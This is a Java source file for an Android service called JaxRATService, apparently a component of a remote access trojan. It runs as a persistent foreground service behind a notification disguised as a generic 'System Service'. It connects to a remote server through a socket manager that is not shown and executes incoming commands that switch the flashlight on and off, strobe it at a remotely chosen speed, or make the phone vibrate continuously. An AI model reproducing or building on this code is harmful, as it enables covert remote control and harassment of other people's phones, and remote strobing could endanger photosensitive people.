package com.ezax.agent;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.util.Log;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

public class JaxRATService extends Service {
    private static final String CHANNEL_ID = "JaxRAT_Channel";
    private CameraManager cameraManager;
    private String cameraId;
    private Handler strobeHandler = new Handler();
    private boolean isStrobe = false;
    private boolean isTorchOn = false;
    private Vibrator vibrator;

    @Override
    public void onCreate() {
        super.onCreate();
        cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        
        try {
            for (String id : cameraManager.getCameraIdList()) {
                CameraCharacteristics characteristics = cameraManager.getCameraCharacteristics(id);
                Boolean flashAvailable = characteristics.get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                Integer facing = characteristics.get(CameraCharacteristics.LENS_FACING);
                if (flashAvailable != null && flashAvailable && facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id; break;
                }
            }
        } catch (CameraAccessException e) { }

        createNotificationChannel();
        startForeground(1, getNotification());
        SocketManager.connect(this);
    }

    public void executeCommand(String cmd) {
        String cleanCmd = cmd.trim();
        if (cleanCmd.equals("senter_on")) { stopStrobe(); setTorch(true); } 
        else if (cleanCmd.equals("senter_off")) { stopStrobe(); setTorch(false); } 
        else if (cleanCmd.startsWith("strobe|")) { 
            String[] parts = cleanCmd.split("\\|");
            if(parts.length > 1) {
                int speed = Integer.parseInt(parts[1]);
                startStrobe(speed);
            }
        }
        else if (cleanCmd.equals("strobe_off")) { stopStrobe(); }
        else if (cleanCmd.equals("getar_on")) { startVibrate(); }
        else if (cleanCmd.equals("getar_off")) { stopVibrate(); }
    }

    private void setTorch(boolean state) {
        try { if (cameraId != null) cameraManager.setTorchMode(cameraId, state); } catch (Exception e) { }
    }

    private void startStrobe(int speed) {
        stopStrobe();
        isStrobe = true;
        strobeHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isStrobe) {
                    setTorch(!isTorchOn);
                    isTorchOn = !isTorchOn;
                    strobeHandler.postDelayed(this, speed);
                }
            }
        });
    }

    private void stopStrobe() {
        isStrobe = false;
        strobeHandler.removeCallbacksAndMessages(null);
        setTorch(false);
    }

    private void startVibrate() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 1000, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    private void stopVibrate() {
        if (vibrator != null) vibrator.cancel();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "JaxRAT Service", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(serviceChannel);
        }
    }
    private Notification getNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID).setContentTitle("System Service").setContentText("Menjalankan layanan...").setSmallIcon(android.R.drawable.ic_menu_compass).setOngoing(true).build();
    }
    @Override public int onStartCommand(Intent intent, int flags, int stopId) { return START_STICKY; }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() { SocketManager.disconnect(); super.onDestroy(); }
}
